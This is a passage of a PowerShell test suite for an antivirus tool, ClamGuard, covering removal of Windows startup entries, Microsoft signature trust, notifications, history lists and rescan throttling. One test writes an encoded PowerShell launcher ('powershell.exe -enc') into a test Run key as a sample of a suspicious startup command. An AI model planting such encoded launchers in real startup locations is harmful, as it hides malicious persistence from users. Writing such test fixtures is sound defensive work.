        $ok = [ClamGuard.StartupRemover]::Remove($msEntry, [ref]$err)
        $rk = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($testRunKey)
        $left = $rk.GetValue('Windows')
        $rk.Close()
        Check 'Retirada: rechaza un destino de Microsoft sin lanzador' (-not $ok -and $left -ne $null -and -not [string]::IsNullOrEmpty($err)) "ok=$ok"
        $rk = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey($testRunKey)
        $rk.SetValue('Lanzador', 'powershell.exe -enc SQBFAFgA')
        $rk.Close()
        $lEntry = New-StartupEntry 'RunKey' 'S-1-5-21-1-2-3-1001' 'Lanzador' 'powershell.exe -enc SQBFAFgA'
        $lEntry.Source = 'HKEY_CURRENT_USER\' + $testRunKey
        $ok = [ClamGuard.StartupRemover]::Remove($lEntry, [ref]$err)
        $rk = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($testRunKey)
        $left = $rk.GetValue('Lanzador')
        $rk.Close()
        Check 'Retirada: con lanzador si se retira aunque sea de Microsoft' ($ok -and $left -eq $null) "err=$err"
    } finally {
        [ClamGuard.StartupRemover]::IsTrustedMicrosoft = $prevTrust
    }
    $notRun = New-StartupEntry 'RunKey' 'S-1-5-21-1-2-3-1001' 'Otro' 'C:\x\otro.exe'
    $notRun.Source = 'HKEY_CURRENT_USER\Software\ClamGuardTest'
    $ok = [ClamGuard.StartupRemover]::Remove($notRun, [ref]$err)
    Check 'Retirada: solo actua sobre claves Run o RunOnce' (-not $ok)

    # StartupRemover: acceso directo en una carpeta de Inicio de prueba.
    $sf = Join-Path $svDir 'Startup'
    New-Item -ItemType Directory -Path $sf | Out-Null
    $lnk = Join-Path $sf 'prueba.lnk'
    Set-Content -Path $lnk -Value 'no es un acceso directo real' -Encoding ASCII
    $keep = Join-Path $sf 'otro.lnk'
    Set-Content -Path $keep -Value 'x' -Encoding ASCII
    $lnkEntry = New-StartupEntry 'StartupFolder' 'Common' 'prueba.lnk' ('"' + (Join-Path $svDir 'noexiste.exe') + '"')
    $lnkEntry.Source = $lnk
    $ok = [ClamGuard.StartupRemover]::Remove($lnkEntry, [ref]$err)
    Check 'Retirada: borra el acceso directo de la carpeta de Inicio' ($ok -and -not (Test-Path $lnk) -and (Test-Path $keep)) "err=$err"

    # Tareas programadas: ruta para schtasks (sin ejecutarlo).
    $tEntry = New-StartupEntry 'ScheduledTask' 'System' 'Carpeta\Tarea|2' 'C:\t\t.exe'
    Check 'Retirada: ruta de la tarea sin el numero de accion' ([ClamGuard.StartupRemover]::TaskPathOf($tEntry) -eq '\Carpeta\Tarea') ([ClamGuard.StartupRemover]::TaskPathOf($tEntry))

    # Confianza real: firma por catalogo de Windows (solo lectura).
    Check 'Confianza: un binario de Windows firmado por catalogo es de Microsoft' ([ClamGuard.StartupTrust]::IsTrustedMicrosoft((Join-Path $env:WINDIR 'System32\notepad.exe')))
    $plain = Join-Path $svDir 'sinfirma.exe'
    Set-Content -Path $plain -Value 'MZ' -Encoding ASCII
    Check 'Confianza: un archivo sin firmar no es de Microsoft' (-not [ClamGuard.StartupTrust]::IsTrustedMicrosoft($plain))
    $copy = Join-Path $svDir 'notepad.exe'
    Copy-Item (Join-Path $env:WINDIR 'System32\notepad.exe') $copy
    Check 'Confianza: fuera de Windows no cuenta aunque este firmado' (-not [ClamGuard.StartupTrust]::IsTrustedMicrosoft($copy))

    # Textos visibles traducidos.
    foreach ($k in @($inUseNote, [ClamGuard.StartupMonitor]::NoteNotRemoved, [ClamGuard.StartupMonitor]::NoteQuarantineFailed,
            [ClamGuard.StartupMonitor]::NoteNotScanned, [ClamGuard.StartupMonitor]::NoteMissing, [ClamGuard.StartupMonitor]::NoteAllowed, [ClamGuard.StartupMonitor]::NoteProtected,
            [ClamGuard.StartupRemover]::ErrorMicrosoft)) {
        Check ('Vigilancia: texto traducido: ' + $k) ($enDict.ContainsKey($k) -and -not [string]::IsNullOrEmpty($enDict[$k]))
    }
} catch {
    Check 'Vigilancia: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    try { [Microsoft.Win32.Registry]::CurrentUser.DeleteSubKeyTree('Software\ClamGuardTest', $false) } catch { }
    Remove-Item $svDir -Recurse -Force -ErrorAction SilentlyContinue
}

# --- Inicio de Windows en la interfaz ------------------------------------------
Section 'Interfaz: Inicio de Windows'
$siFile = [ClamGuard.StartupEventStore]::FilePath
$siSaved = $siFile + '.guardado'
$script:siBalloons = New-Object System.Collections.ArrayList
$script:siAsks = New-Object System.Collections.ArrayList
$script:siAnswer = [System.Windows.Forms.DialogResult]::No
$script:siRemoved = New-Object System.Collections.ArrayList
$script:siRemoveError = $null
$siAsk = { param($t, $c, $b, $i)
    [void]$script:siAsks.Add([string]$t + '|' + [string]$b)
    if ($b -eq [System.Windows.Forms.MessageBoxButtons]::YesNo) { $script:siAnswer } else { [System.Windows.Forms.DialogResult]::OK }
}
$siHook = [Action[string, string, System.Windows.Forms.ToolTipIcon]]{ param($t, $x, $i) [void]$script:siBalloons.Add([string]$t + '|' + [string]$x + '|' + [string]$i) }
$siSid = 'S-1-5-21-1111-2222-3333-1001'
function New-StartupTestEvent([string]$verdict, [string]$name, [string]$target, [double]$hoursAgo, [bool]$removed, [string]$note) {
    $e = New-Object ClamGuard.StartupEvent
    $e.Utc = [DateTime]::UtcNow.AddHours(-$hoursAgo)
    $e.Location = [ClamGuard.StartupLocation]::RunKey
    $e.Name = $name
    $e.Command = '"' + $target + '" --min'
    $e.Target = $target
    $e.Source = 'HKEY_USERS\' + $siSid + '\Software\Microsoft\Windows\CurrentVersion\Run'
    $e.Scope = $siSid
    $e.Verdict = [Enum]::Parse([ClamGuard.StartupVerdict], $verdict)
    $e.Removed = $removed
    $e.Note = $note
    [ClamGuard.StartupEventStore]::Append($e)
    return $e
}
function Get-SiRow($page, [string]$name) {
    $found = @($page.StartupList.Items | Where-Object { $_.SubItems[1].Text -eq $name })
    if ($found.Count -eq 0) { return $null }
    return $found[0]
}
function Select-SiRow($page, [string]$name) {
    foreach ($it in $page.StartupList.Items) { $it.Selected = $false }
    $row = Get-SiRow $page $name
    if ($row -ne $null) { $row.Selected = $true; $row.Focused = $true }
}
function Get-SiStored([long]$id) {
    return @([ClamGuard.StartupEventStore]::Load() | Where-Object { $_.Id -eq $id })[0]
}
$siMf = $null
$siMf2 = $null
$siForm = $null
$siEnForm = $null
try {
    if (Test-Path $siFile) { Move-Item $siFile $siSaved -Force }
    [ClamGuard.StateStore]::Mutate([Action[ClamGuard.AppState]]{ param($s) $s.LastStartupEventShown = 0 })
    $siClean = New-StartupTestEvent 'Clean' 'AppLimpia' 'C:\Programas\limpia.exe' 1 $false $null
    $siThreat = New-StartupTestEvent 'Threat' 'AppMala' 'C:\Users\Ana\AppData\Roaming\mala.exe' 2 $true $null
    $siProt = New-StartupTestEvent 'Threat' 'AppProtegida' 'C:\Program Files\Windows Defender\MsMpEng.exe' 3 $false ([ClamGuard.StartupMonitor]::NoteProtected)
    $siSusp = New-StartupTestEvent 'Suspicious' 'Comando' 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' 4 $false $null
    $siOld = New-StartupTestEvent 'Clean' 'AppVieja' 'C:\Programas\vieja.exe' 48 $false $null

    # Globos: uno por evento nuevo de menos de 24 h, a traves del gancho de prueba.
    $siMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $siMf.BalloonHook = $siHook
    $siMf.CheckStartupNotifications()
    $siTexts = @($script:siBalloons)
    $added = ' se ha a' + [char]0x00F1 + 'adido al inicio de Windows'
    Check 'Inicio: un globo por cada evento nuevo de menos de 24 h' ($siTexts.Count -eq 4) ($siTexts -join ' / ')
    Check 'Inicio: globo de una entrada limpia' (@($siTexts | Where-Object { $_.Contains('AppLimpia' + $added) -and $_.Contains('C:\Programas\limpia.exe') -and $_.EndsWith('|Info') }).Count -eq 1) ($siTexts -join ' / ')
    Check 'Inicio: globo de amenaza, como amenaza' (@($siTexts | Where-Object { $_.Contains('Amenaza en el inicio de Windows: AppMala') -and $_.StartsWith('ClamGuard: amenaza detectada|') -and $_.EndsWith('|Warning') }).Count -eq 1) ($siTexts -join ' / ')
    Check 'Inicio: globo de comando sospechoso' (@($siTexts | Where-Object { $_.Contains('Comando sospechoso en el inicio de Windows: Comando') -and $_.EndsWith('|Warning') }).Count -eq 1) ($siTexts -join ' / ')
    Check 'Inicio: un evento de hace 2 dias no produce globo' (@($siTexts | Where-Object { $_.Contains('AppVieja') }).Count -eq 0)
    $script:siBalloons.Clear()
    $siMf.CheckStartupNotifications()
    Check 'Inicio: los globos no se repiten' ($script:siBalloons.Count -eq 0) (@($script:siBalloons) -join ' / ')
    Check 'Inicio: el ultimo Id mostrado se guarda en el estado' ([ClamGuard.StateStore]::Load().LastStartupEventShown -eq $siOld.Id) ("estado=" + [ClamGuard.StateStore]::Load().LastStartupEventShown + " id=" + $siOld.Id)
    $siMf2 = [ClamGuard.MainForm]::new($false, $null, $true)
    $siMf2.BalloonHook = $siHook
    $siMf2.CheckStartupNotifications()
    Check 'Inicio: al volver a abrir la interfaz no se repiten' ($script:siBalloons.Count -eq 0) (@($script:siBalloons) -join ' / ')
    $siMf2.Dispose(); $siMf2 = $null
    $siNew = New-StartupTestEvent 'Clean' 'AppNueva' 'C:\Programas\nueva.exe' 0 $false $null
    $siMf.CheckStartupNotifications()
    Check 'Inicio: un evento posterior produce su globo' ($script:siBalloons.Count -eq 1 -and ([string]$script:siBalloons[0]).Contains('AppNueva')) (@($script:siBalloons) -join ' / ')
    $siMf.NavigateForBalloon()
    $siMfPage = $siMf.Pages.Current
    Check 'Inicio: al pulsar el globo se abre la lista del inicio' ($siMf.Pages.CurrentKey -eq 'history' -and $siMfPage -is [ClamGuard.HistoryPage] -and $siMfPage.StartupList.Items.Count -eq 6) ("pagina=" + $siMf.Pages.CurrentKey)
    $siMf.Dispose(); $siMf = $null

    # Lista en Historial.
    $siForm = New-Object System.Windows.Forms.Form
    $siForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $siHp = New-Object ClamGuard.HistoryPage
    $siHp.Ask = $siAsk
    $siHp.RemoveStartupEntry = [Func[ClamGuard.StartupEntry, string]]{ param($en) [void]$script:siRemoved.Add($en); $script:siRemoveError }
    $siHp.Dock = [System.Windows.Forms.DockStyle]::Fill
    $siForm.Controls.Add($siHp)
    foreach ($c in (Get-Descendants $siHp)) { $null = $c.Handle }
    $siHp.OnPageShown()
    $siCols = @($siHp.StartupList.Columns | ForEach-Object { $_.Text })
    Check 'Inicio: tarjeta Inicio de Windows con Fecha, Nombre, Ruta y Estado' ($siHp.StartupCard -is [ClamGuard.SectionCard] -and $siHp.StartupCard.Title -eq 'Inicio de Windows' -and $siHp.StartupList -is [ClamGuard.StyledListView] -and ($siCols -join ',') -eq 'Fecha,Nombre,Ruta,Estado' -and $siHp.RemoveStartupButton.Text -eq 'Quitar del inicio') ($siCols -join ',')
    Check 'Inicio: la lista tiene tambien el evento de hace 2 dias, el mas reciente primero' ($siHp.StartupList.Items.Count -eq 6 -and $siHp.StartupList.Items[0].SubItems[1].Text -eq 'AppNueva' -and (Get-SiRow $siHp 'AppVieja') -ne $null) ("filas=" + $siHp.StartupList.Items.Count)
    $siState = @{}
    foreach ($n in 'AppLimpia', 'AppMala', 'AppProtegida', 'Comando') { $siState[$n] = (Get-SiRow $siHp $n).SubItems[3].Text }
    Check 'Inicio: estados Limpio, Quitado, Amenaza y Sospechoso' ($siState['AppLimpia'] -eq 'Limpio' -and $siState['AppMala'] -eq 'Quitado' -and $siState['AppProtegida'] -eq 'Amenaza' -and $siState['Comando'] -eq 'Sospechoso') (($siState.GetEnumerator() | ForEach-Object { $_.Key + '=' + $_.Value }) -join ' ')
    Check 'Inicio: la ruta es la del archivo' ((Get-SiRow $siHp 'AppLimpia').SubItems[2].Text -eq 'C:\Programas\limpia.exe')
    Select-SiRow $siHp 'AppProtegida'
    Check 'Inicio: la amenaza sin accion se muestra con su nota' ($siHp.RemoveStartupButton.Enabled -and $siHp.StartupDetail.Text.Contains('Archivo de Microsoft')) ("detalle=" + $siHp.StartupDetail.Text)

    # Quitar del inicio: No no hace nada.
    Select-SiRow $siHp 'AppLimpia'
    $script:siAsks.Clear(); $script:siRemoved.Clear()
    $script:siAnswer = [System.Windows.Forms.DialogResult]::No
    $onClick.Invoke($siHp.RemoveStartupButton, @([EventArgs]::Empty))
    Check 'Inicio: Quitar del inicio pregunta y con No no quita nada' ($script:siAsks.Count -eq 1 -and $script:siAsks[0].Contains('AppLimpia') -and $script:siAsks[0].EndsWith('|YesNo') -and $script:siRemoved.Count -eq 0 -and (Get-SiRow $siHp 'AppLimpia').SubItems[3].Text -eq 'Limpio' -and -not (Get-SiStored $siClean.Id).Removed) ($script:siAsks -join ' / ')

    # Con Si se quita la entrada de su usuario (no la de quien abre la interfaz) y la fila pasa a Quitado.
    $script:siAnswer = [System.Windows.Forms.DialogResult]::Yes
    $script:siAsks.Clear()
    $onClick.Invoke($siHp.RemoveStartupButton, @([EventArgs]::Empty))
    $siEntry = if ($script:siRemoved.Count -eq 1) { $script:siRemoved[0] } else { $null }
    Check 'Inicio: con Si se llama a la retirada con la entrada del evento' ($siEntry -ne $null -and $siEntry.Name -eq 'AppLimpia' -and $siEntry.Scope -eq $siSid -and $siEntry.Source -eq $siClean.Source -and $siEntry.Location -eq [ClamGuard.StartupLocation]::RunKey -and $siEntry.Command -eq $siClean.Command) ("llamadas=" + $script:siRemoved.Count)
    Check 'Inicio: tras quitarla la fila pasa a Quitado y se guarda' ((Get-SiRow $siHp 'AppLimpia').SubItems[3].Text -eq 'Quitado' -and (Get-SiStored $siClean.Id).Removed -and $script:siAsks.Count -eq 1) ("estado=" + (Get-SiRow $siHp 'AppLimpia').SubItems[3].Text + " avisos=" + ($script:siAsks -join ' / '))

    # Ya quitada: sin accion.
    Select-SiRow $siHp 'AppMala'
    $script:siAsks.Clear(); $script:siRemoved.Clear()
    Check 'Inicio: una entrada ya quitada no se puede quitar' (-not $siHp.RemoveStartupButton.Enabled)
    $onClick.Invoke($siHp.RemoveStartupButton, @([EventArgs]::Empty))
    Check 'Inicio: pulsar sobre una entrada ya quitada no hace nada' ($script:siAsks.Count -eq 0 -and $script:siRemoved.Count -eq 0)

    # La negativa de la retirada se avisa, sin excepciones, y la fila no cambia.
    Select-SiRow $siHp 'Comando'
    $script:siRemoveError = [ClamGuard.StartupRemover]::ErrorMicrosoft
    $onClick.Invoke($siHp.RemoveStartupButton, @([EventArgs]::Empty))
    Check 'Inicio: si la retirada se niega se avisa y la fila sigue igual' ($script:siRemoved.Count -eq 1 -and $script:siAsks.Count -eq 2 -and $script:siAsks[1].Contains([ClamGuard.StartupRemover]::ErrorMicrosoft) -and (Get-SiRow $siHp 'Comando').SubItems[3].Text -eq 'Sospechoso' -and -not (Get-SiStored $siSusp.Id).Removed) ($script:siAsks -join ' / ')
    $script:siRemoveError = $null

    # Un evento nuevo aparece al volver a la pagina.
    $siHp.OnPageHidden()
    $null = New-StartupTestEvent 'Clean' 'AppOtra' 'C:\Programas\otra.exe' 0 $false $null
    $siHp.OnPageShown()
    Check 'Inicio: al volver a la pagina aparece el evento nuevo' ($siHp.StartupList.Items.Count -eq 7 -and $siHp.StartupList.Items[0].SubItems[1].Text -eq 'AppOtra')
    # Con mas filas de las que caben solo hay barra vertical: sin barra horizontal sobrante.
    foreach ($i in 1..8) { [ClamGuard.ThreatHistory]::Add(('C:\pruebas\barra' + $i + '.exe'), ('Win.Test.Barra-' + $i), 'cuarentena', '') }
    $siBarForm = New-Object System.Windows.Forms.Form
    try {
        $siBarForm.ClientSize = New-Object System.Drawing.Size 1000, 700
        $siBar = New-Object ClamGuard.HistoryPage
        $siBar.Dock = [System.Windows.Forms.DockStyle]::Fill
        $siBarForm.Controls.Add($siBar)
        foreach ($c in (Get-Descendants $siBar)) { $null = $c.Handle }
        $siBar.OnPageShown()
        $siBars = @($siBar.List, $siBar.StartupList) | ForEach-Object { "filas=$($_.Items.Count) alto=$($_.Height) cliente=$($_.ClientSize.Height)" }
        Check 'Inicio: las listas no muestran una barra horizontal que no hace falta' ($siBar.List.Items.Count -ge 8 -and $siBar.List.ClientSize.Height -eq $siBar.List.Height -and $siBar.StartupList.ClientSize.Height -eq $siBar.StartupList.Height) ($siBars -join ' / ')
    } finally {
        $siBarForm.Dispose()
    }

    # Ingles.
    [ClamGuard.L10n]::Load('en')
    $siEnForm = New-Object System.Windows.Forms.Form
    $siEnForm.ClientSize = New-Object System.Drawing.Size 1000, 700
    $siEn = New-Object ClamGuard.HistoryPage
    $siEn.Dock = [System.Windows.Forms.DockStyle]::Fill
    $siEnForm.Controls.Add($siEn)
    foreach ($c in (Get-Descendants $siEn)) { $null = $c.Handle }
    [ClamGuard.L10n]::Apply($siEnForm)
    $siEn.OnPageShown()
    Select-SiRow $siEn 'AppProtegida'
    $siEnCols = @($siEn.StartupList.Columns | ForEach-Object { $_.Text })
    $siEnState = @{}
    foreach ($n in 'AppLimpia', 'AppProtegida', 'Comando', 'AppNueva') { $siEnState[$n] = (Get-SiRow $siEn $n).SubItems[3].Text }
    Check 'Inicio: lista en ingles' ($siEn.StartupCard.Title -eq 'Windows startup' -and ($siEnCols -join ',') -eq 'Date,Name,Path,Status' -and $siEn.RemoveStartupButton.Text -eq 'Remove from startup' -and $siEnState['AppLimpia'] -eq 'Removed' -and $siEnState['AppProtegida'] -eq 'Threat' -and $siEnState['Comando'] -eq 'Suspicious' -and $siEnState['AppNueva'] -eq 'Clean' -and $siEn.StartupDetail.Text.IndexOfAny($accents) -lt 0 -and $siEn.StartupCard.Description.IndexOfAny($accents) -lt 0) ("titulo=" + $siEn.StartupCard.Title + " cols=" + ($siEnCols -join ',') + " boton=" + $siEn.RemoveStartupButton.Text + " estados=" + (($siEnState.GetEnumerator() | ForEach-Object { $_.Key + '=' + $_.Value }) -join ' ') + " detalle=" + $siEn.StartupDetail.Text)
    $enBalloons = @()
    foreach ($ev in @($siClean, $siThreat, $siSusp)) {
        $bt = $null; $bx = $null; $bi = [System.Windows.Forms.ToolTipIcon]::None
        $null = [ClamGuard.MainForm]::StartupBalloon($ev, [ref]$bt, [ref]$bx, [ref]$bi)
        $enBalloons += ($bt + '|' + $bx)
    }
    Check 'Inicio: globos en ingles' ($enBalloons[0].Contains('AppLimpia was added to Windows startup') -and $enBalloons[1].Contains('Threat in Windows startup: AppMala') -and $enBalloons[1].StartsWith('ClamGuard: threat detected|') -and $enBalloons[2].Contains('Suspicious command in Windows startup: Comando')) ($enBalloons -join ' / ')
    $script:siAsks.Clear()
    $siEn.Ask = $siAsk
    $siEn.RemoveStartupEntry = [Func[ClamGuard.StartupEntry, string]]{ param($en) [ClamGuard.StartupRemover]::ErrorMicrosoft }
    $script:siAnswer = [System.Windows.Forms.DialogResult]::Yes
    Select-SiRow $siEn 'AppNueva'
    $onClick.Invoke($siEn.RemoveStartupButton, @([EventArgs]::Empty))
    Check 'Inicio: pregunta y aviso en ingles' ($script:siAsks.Count -eq 2 -and ($script:siAsks -join ' ').IndexOfAny($accents) -lt 0 -and $script:siAsks[1].Contains('Not removed: it is a Windows program signed by Microsoft.')) ($script:siAsks -join ' / ')
} catch {
    Check 'Inicio: las pruebas se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($siMf -ne $null) { $siMf.Dispose() }
    if ($siMf2 -ne $null) { $siMf2.Dispose() }
    if ($siForm -ne $null) { $siForm.Dispose() }
    if ($siEnForm -ne $null) { $siEnForm.Dispose() }
    [ClamGuard.L10n]::Load('es-ES')
    if (Test-Path $siFile) { Remove-Item $siFile -Force }
    if (Test-Path $siSaved) { Move-Item $siSaved $siFile -Force }
}

# --- Proteccion: una amenaza del arranque avisa una sola vez -----------------------------
Section 'Proteccion: amenaza del arranque sin globo doble'
$dbMf = $null
try {
    if (Test-Path $siFile) { Move-Item $siFile $siSaved -Force }
    [ClamGuard.StateStore]::Mutate([Action[ClamGuard.AppState]]{ param($s) $s.LastStartupEventShown = 0 })
    $script:siBalloons.Clear()
    $dbMf = [ClamGuard.MainForm]::new($false, $null, $true)
    $dbMf.BalloonHook = $siHook
    $dbPath = 'C:\Users\Ana\AppData\Roaming\doble.exe'

    # El servicio pone en cuarentena (amenaza generica) y luego escribe el evento del arranque.
    [ClamGuard.StateStore]::RecordThreat($dbPath, 'Win.Test.Doble')
    $null = New-StartupTestEvent 'Threat' 'AppDoble' $dbPath 0 $true $null
    $dbMf.CheckThreatNotification()
    $dbMf.CheckStartupNotifications()
    $dbTexts = @($script:siBalloons)
    Check 'Inicio: amenaza del arranque, un solo globo (el del inicio)' ($dbTexts.Count -eq 1 -and $dbTexts[0].Contains('Amenaza en el inicio de Windows: AppDoble')) ($dbTexts -join ' / ')

    # Mismo caso, con el orden del temporizador (primero el arranque).
    $script:siBalloons.Clear()
    $dbPath2 = 'C:\Users\Ana\AppData\Roaming\doble2.exe'
    [ClamGuard.StateStore]::RecordThreat($dbPath2.ToUpperInvariant(), 'Win.Test.Doble2')
    $null = New-StartupTestEvent 'Threat' 'AppDoble2' $dbPath2 0 $true $null
    $dbMf.CheckStartupNotifications()
    $dbMf.CheckThreatNotification()
    $dbTexts = @($script:siBalloons)
    Check 'Inicio: amenaza del arranque, un solo globo tambien en el orden del temporizador' ($dbTexts.Count -eq 1 -and $dbTexts[0].Contains('AppDoble2')) ($dbTexts -join ' / ')

    # Una amenaza de otro archivo sigue avisando con el globo generico.
    $script:siBalloons.Clear()
    [ClamGuard.StateStore]::RecordThreat('C:\Users\Ana\Downloads\otra.exe', 'Win.Test.Otra')
    $dbMf.CheckStartupNotifications()
    $dbMf.CheckThreatNotification()
    $dbTexts = @($script:siBalloons)
    Check 'Inicio: una amenaza fuera del arranque avisa como siempre' ($dbTexts.Count -eq 1 -and $dbTexts[0].StartsWith('ClamGuard: amenaza detectada|Win.Test.Otra') -and $dbTexts[0].Contains('C:\Users\Ana\Downloads\otra.exe') -and $dbTexts[0].EndsWith('|Warning')) ($dbTexts -join ' / ')

    # El mismo archivo detectado mucho despues de su evento del arranque tambien avisa.
    $script:siBalloons.Clear()
    $dbOld = 'C:\Users\Ana\AppData\Roaming\antigua.exe'
    $null = New-StartupTestEvent 'Threat' 'AppAntigua' $dbOld 2 $true $null
    $dbMf.CheckStartupNotifications()
    $script:siBalloons.Clear()
    [ClamGuard.StateStore]::RecordThreat($dbOld, 'Win.Test.Antigua')
    $dbMf.CheckThreatNotification()
    $dbTexts = @($script:siBalloons)
    Check 'Inicio: el mismo archivo horas despues avisa con el globo generico' ($dbTexts.Count -eq 1 -and $dbTexts[0].Contains('Win.Test.Antigua')) ($dbTexts -join ' / ')
} catch {
    Check 'Inicio: las pruebas del globo doble se ejecutan sin errores' $false $_.Exception.Message
} finally {
    if ($dbMf -ne $null) { $dbMf.Dispose() }
    if (Test-Path $siFile) { Remove-Item $siFile -Force }
    if (Test-Path $siSaved) { Move-Item $siSaved $siFile -Force }
}

# --- Correcciones de la revision final ---------------------------------------------------
Section 'Proteccion: correcciones de la revision final'
Add-Type -ReferencedAssemblies $refDll, 'System.Runtime.Serialization' -TypeDefinition @"
using System;
using System.Collections.Generic;
public class RfClock
{
    public DateTime Now = new DateTime(2026, 12, 10, 8, 0, 0, DateTimeKind.Utc);
    public DateTime Get() { return Now; }
    public Func<DateTime> AsFunc() { return Get; }
}
public class RfRemoval : ClamGuard.IDeviceRemovalNotifier
{
    public List<string> Tracked = new List<string>();
    public bool Fail;
    public bool Throw;
    public event Action<string> QueryRemove;
    public event Action<string> QueryRemoveFailed;
    public event Action<string> RemoveComplete;
    public bool Track(string root) { if (Throw) throw new InvalidOperationException("falla"); if (Fail) return false; Tracked.Add(root); return true; }
    public void Untrack(string root) { }
    public void FireQueryRemove(string root) { if (QueryRemove != null) QueryRemove(root); }
    public void FireQueryRemoveFailed(string root) { if (QueryRemoveFailed != null) QueryRemoveFailed(root); }
    public void FireRemoveComplete(string root) { if (RemoveComplete != null) RemoveComplete(root); }
}
public class RfUsb
{
    public List<ClamGuard.UsbVolume> Volumes = new List<ClamGuard.UsbVolume>();
    public List<string> Scanned = new List<string>();
    public IList<ClamGuard.UsbVolume> Source() { return new List<ClamGuard.UsbVolume>(Volumes); }
    public void Scan(ClamGuard.UsbVolume v) { Scanned.Add(v.Root); }
    public void Attach(ClamGuard.RemovableDriveWatcher w) { w.VolumeSource = Source; w.ScanAction = Scan; }
    public void Add(string root, string serial)
    {
        ClamGuard.UsbVolume v = new ClamGuard.UsbVolume();
        v.Root = root; v.Serial = serial;
        Volumes.Add(v);
    }
    public static Func<ClamGuard.AppSettings> Fixed(ClamGuard.AppSettings s) { return delegate { return s; }; }
}
public class RfSource : ClamGuard.IStartupSource
{
    public List<ClamGuard.StartupEntry> Entries = new List<ClamGuard.StartupEntry>();
    public IList<ClamGuard.StartupEntry> Read() { return new List<ClamGuard.StartupEntry>(Entries); }
}
"@
try {
Add-Type -ReferencedAssemblies $refDll, 'System.Runtime.Serialization' -TypeDefinition @"
using System;
using System.Collections.Generic;
public class RfActions
{
    public List<string> Scanned = new List<string>();
    public List<string> Quarantined = new List<string>();
    public List<string> Removed = new List<string>();
    public HashSet<string> Infected = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public HashSet<string> Existing = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public HashSet<string> TooBig = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public HashSet<string> Limits = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
    public Dictionary<string, string> InQuarantine = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
    public ClamGuard.ClamdScanResult Scan(string path)
    {
        Scanned.Add(path);
        if (!Existing.Contains(path)) return ClamGuard.ClamdScanResult.ErrorResult("El archivo no existe.");
        if (TooBig.Contains(path)) return ClamGuard.ClamdScanResult.ErrorResult(ClamGuard.StartupMonitor.ErrorTooBig);
        ClamGuard.ClamdScanResult r = new ClamGuard.ClamdScanResult();
        if (Limits.Contains(path)) { r.Infected = true; r.Signature = "Heuristics.Limits.Exceeded.MaxScanSize"; }
        else if (Infected.Contains(path)) { r.Infected = true; r.Signature = "Win.Test.RF-1"; }
        else r.Clean = true;
        return r;
    }
    public bool IsTrusted(string path) { return false; }
    public void Quarantine(string path, string signature) { Quarantined.Add(path); }
    public bool Remove(ClamGuard.StartupEntry e) { Removed.Add(e.Name); return true; }
    public bool Exists(string path) { return Existing.Contains(path); }
    public string QuarantinedThreat(string path) { string s; return InQuarantine.TryGetValue(path, out s) ? s : null; }
    public ClamGuard.StartupMonitor Create(ClamGuard.IStartupSource source, string baseline)
    {
        ClamGuard.StartupMonitor m = new ClamGuard.StartupMonitor(source, Scan, IsTrusted, Quarantine, baseline);
        m.FileExists = Exists;
        m.RemoveEntry = Remove;
        m.SignerOf = delegate (string p) { return null; };
        m.IsProtectedMicrosoft = delegate (string p) { return false; };
        m.QuarantinedThreat = QuarantinedThreat;
        return m;
    }
}
"@
} catch {
    Check 'Correcciones: los tipos de prueba compilan' $false $_.Exception.Message
}

# 1. Analisis completo de una carpeta: como mucho uno por carpeta y periodo; las peticiones se juntan.
try {
    $rfClock = New-Object RfClock
    $thr = New-Object ClamGuard.RescanThrottle ([TimeSpan]::FromMinutes(60)), $rfClock.AsFunc()
    $rA = 'C:\Users\ana\AppData\Local'
    $rB = 'E:\'
    Check 'Reanalisis: la primera peticion es nueva' ($thr.Request($rA))
    Check 'Reanalisis: una segunda peticion pendiente se junta con la primera' (-not $thr.Request($rA))
    $due = $thr.TakeDue()
    Check 'Reanalisis: la primera vez se analiza en el acto' ($due -eq $rA) "due=$due"
    Check 'Reanalisis: no queda nada pendiente' ($thr.TakeDue() -eq $null -and $thr.PendingCount -eq 0)
    Check 'Reanalisis: otro desbordamiento en el periodo queda pendiente' ($thr.Request($rA))
    $merged = $thr.Request($rA) -or $thr.Request($rA)
    Check 'Reanalisis: los siguientes se juntan con el pendiente' (-not $merged -and $thr.PendingCount -eq 1)
    Check 'Reanalisis: dentro del periodo no se repite' ($thr.TakeDue() -eq $null)
    $rfClock.Now = $rfClock.Now.AddMinutes(59)
    Check 'Reanalisis: a los 59 min sigue esperando' ($thr.TakeDue() -eq $null)
    [void]$thr.Request($rB)
    Check 'Reanalisis: otra carpeta tiene su propio periodo' ($thr.TakeDue() -eq $rB)
    $rfClock.Now = $rfClock.Now.AddMinutes(2)
    $due = $thr.TakeDue()
    Check 'Reanalisis: pasado el periodo se hace un unico analisis' ($due -eq $rA -and $thr.TakeDue() -eq $null) "due=$due"
    [void]$thr.Request($rA)
    $thr.Forget($rA)
    Check 'Reanalisis: una carpeta que deja de vigilarse no queda pendiente' ($thr.PendingCount -eq 0)

    # Exclusiones durante el recorrido.
    $rx = Join-Path $work 'rf-rescan'
    New-Item -ItemType Directory -Force -Path (Join-Path $rx 'System Volume Information'), (Join-Path $rx 'Excluida'), (Join-Path $rx 'Normal') | Out-Null
    Set-Content (Join-Path $rx 'System Volume Information\x.dat') 'x'
    Set-Content (Join-Path $rx 'Excluida\e.exe') 'x'
    Set-Content (Join-Path $rx 'Normal\n.exe') 'x'
    Set-Content (Join-Path $rx 'suelto.exe') 'x'
    $noPats = New-Object 'System.Collections.Generic.List[string]'
    $skip = [Func[string,bool]]{ param($p) [ClamGuard.FileMonitor]::IsIgnoredPath($p) -or $p -like '*\Excluida' -or $p -like '*\Excluida\*' }
    $tg = [ClamGuard.FileMonitor]::RescanTargets($rx, $false, $noPats, $skip)
